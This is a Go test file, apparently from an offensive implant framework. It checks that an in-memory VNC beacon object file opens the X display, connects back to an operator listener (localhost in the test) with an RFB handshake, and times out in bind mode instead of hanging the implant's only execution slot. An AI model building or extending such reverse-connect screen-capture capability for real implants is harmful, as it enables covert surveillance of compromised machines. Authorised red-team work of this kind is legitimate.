package vncbof

// End-to-end proof for the in-memory VNC server BOF: load the real ELF object
// through the real loader, let it dial back, and read the RFB handshake off the
// wire. Anything less (the object exists, the command was accepted, a port is
// listening) does not show that an operator would see a screen.
//
// The test needs three things the loader cannot fake: cgo, Linux, and a
// reachable X display. It skips when any is missing rather than passing
// vacuously — on a developer Mac it will always skip, and that is the honest
// answer, not a green tick.

import (
	"net"
	"os"
	"os/exec"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"

	"internal/sync-mesh/pkg/bof"
)

// displayAnswers reports whether something is actually listening on the X
// socket. Checking that the FILE exists is not enough and is the exact trap the
// demo's VNC container fell into: a dead X server leaves /tmp/.X11-unix/X0
// behind, the next Xvfb refuses to start ("Server is already active for display
// 0"), every X client dies, and the only symptom an operator sees is the VNC
// BOF reporting "XOpenDisplay(NULL) failed". Connecting to the socket tells the
// truth; stat() does not.
func displayAnswers() bool {
	c, err := net.Dial("unix", "/tmp/.X11-unix/X0")
	if err != nil {
		return false
	}
	c.Close()
	return true
}

// ensureDisplay returns a DISPLAY value that answers, starting a throwaway Xvfb
// if none is up. The returned cleanup stops anything it started.
func ensureDisplay(t *testing.T) (cleanup func()) {
	t.Helper()
	if displayAnswers() {
		t.Log("using the X display already on :0")
		os.Setenv("DISPLAY", ":0")
		return func() {}
	}
	xvfb, err := exec.LookPath("Xvfb")
	if err != nil {
		t.Skip("no X display on :0 and no Xvfb to start one — the VNC BOF " +
			"captures a real screen, so there is nothing to measure here")
	}
	// Clear the leftovers of a previous server before starting, or Xvfb exits
	// with "Server is already active for display 0".
	os.Remove("/tmp/.X11-unix/X0")
	os.Remove("/tmp/.X0-lock")
	cmd := exec.Command(xvfb, ":0", "-screen", "0", "640x480x24", "-ac", "-nolisten", "tcp")
	if err := cmd.Start(); err != nil {
		t.Skipf("starting Xvfb: %v", err)
	}
	ready := false
	for i := 0; i < 100; i++ {
		if displayAnswers() {
			ready = true
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	if !ready {
		_ = cmd.Process.Kill()
		_, _ = cmd.Process.Wait()
		t.Skip("Xvfb started but never answered on :0")
	}
	os.Setenv("DISPLAY", ":0")
	return func() {
		_ = cmd.Process.Kill()
		_, _ = cmd.Process.Wait()
		// Leave no stale socket for the next test to trip over — the very
		// failure mode this helper exists to avoid.
		os.Remove("/tmp/.X11-unix/X0")
		os.Remove("/tmp/.X0-lock")
	}
}

// TestVNCBofReverseConnectServesRFB is the whole claim in one test: the BOF
// opens the display, dials back to the operator's listener and speaks RFB.
func TestVNCBofReverseConnectServesRFB(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skipf("the ELF VNC object needs Linux; this is %s", runtime.GOOS)
	}
	if !bof.LoaderActive {
		t.Skip("this build has no in-memory loader (needs cgo)")
	}
	obj, err := Object("linux", runtime.GOARCH)
	if err != nil {
		t.Fatalf("no embedded VNC object for linux/%s: %v", runtime.GOARCH, err)
	}
	defer ensureDisplay(t)()

	// The operator side: the controller listens, the BOF dials back. The BOF
	// parses the host as a dotted quad, so 127.0.0.1 — not "localhost".
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listening: %v", err)
	}
	defer ln.Close()
	port := ln.Addr().(*net.TCPAddr).Port

	done := make(chan bof.Result, 1)
	go func() {
		done <- bof.Run(obj, "go",
			bof.PackArgs("connect", "127.0.0.1", strconv.Itoa(port)))
	}()

	if tl, ok := ln.(*net.TCPListener); ok {
		_ = tl.SetDeadline(time.Now().Add(30 * time.Second))
	}
	conn, err := ln.Accept()
	if err != nil {
		// The BOF's own words are far more useful than "accept timed out".
		select {
		case res := <-done:
			t.Fatalf("the BOF never dialled back. Its own report: err=%v output=%q",
				res.Err, strings.TrimSpace(res.Output))
		case <-time.After(5 * time.Second):
			t.Fatalf("the BOF never dialled back and never returned either: %v", err)
		}
	}
	defer conn.Close()

	// RFB 003.008\n — 12 bytes, the server speaking first.
	_ = conn.SetReadDeadline(time.Now().Add(10 * time.Second))
	banner := make([]byte, 12)
	if _, err := conn.Read(banner); err != nil {
		t.Fatalf("reading the RFB banner: %v", err)
	}
	if got := string(banner); !strings.HasPrefix(got, "RFB 003.") {
		t.Fatalf("not an RFB handshake: %q", got)
	}
	t.Logf("the BOF dialled back and announced %q", strings.TrimSpace(string(banner)))

	// Closing the socket must end the BOF's session — otherwise it holds the
	// loader's global lock forever and no further BOF can run.
	conn.Close()
	select {
	case res := <-done:
		t.Logf("session ended cleanly: err=%v output=%q", res.Err, strings.TrimSpace(res.Output))
	case <-time.After(20 * time.Second):
		t.Error("the BOF did not return after the viewer disconnected — it still " +
			"holds the loader lock, which blocks every other BOF on this implant")
	}
}

// TestVNCBofBindModeGivesUp is the regression for the defect that bricked a
// whole rascal: bind mode called accept() with no timeout, so with no viewer the
// BOF never returned and never released the single BOF execution slot. Every
// later BOF on that host then hung with no output and no error.
//
// The wait is passed as the optional 4th argument so the test takes seconds
// rather than the two-minute default.
func TestVNCBofBindModeGivesUp(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skipf("the ELF VNC object needs Linux; this is %s", runtime.GOOS)
	}
	if !bof.LoaderActive {
		t.Skip("this build has no in-memory loader (needs cgo)")
	}
	obj, err := Object("linux", runtime.GOARCH)
	if err != nil {
		t.Fatalf("no embedded VNC object for linux/%s: %v", runtime.GOARCH, err)
	}
	defer ensureDisplay(t)()

	// Port 0 is not usable for bind, so pick a free one and release it.
	probe, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("picking a port: %v", err)
	}
	port := probe.Addr().(*net.TCPAddr).Port
	probe.Close()

	done := make(chan bof.Result, 1)
	start := time.Now()
	go func() {
		done <- bof.Run(obj, "go",
			bof.PackArgs("bind", "127.0.0.1", strconv.Itoa(port), "3"))
	}()

	select {
	case res := <-done:
		took := time.Since(start)
		t.Logf("bind mode returned after %s: err=%v output=%q",
			took.Round(time.Millisecond), res.Err, strings.TrimSpace(res.Output))
		if res.Err == nil && !strings.Contains(res.Output, "no viewer connected") {
			t.Errorf("expected the give-up message, got output %q", res.Output)
		}
		if took < 2*time.Second {
			t.Errorf("returned after %s — too fast to have waited for a viewer at all; "+
				"bind/listen probably failed instead", took)
		}
	case <-time.After(45 * time.Second):
		t.Fatal("bind mode never returned: accept() is still unbounded, so this BOF " +
			"permanently holds the implant's only BOF execution slot")
	}

	// And the slot must be free again afterwards.
	if name, elapsed, busy := bof.InFlight(); busy {
		t.Errorf("the execution slot is still held by %q after %s", name, elapsed)
	}
}
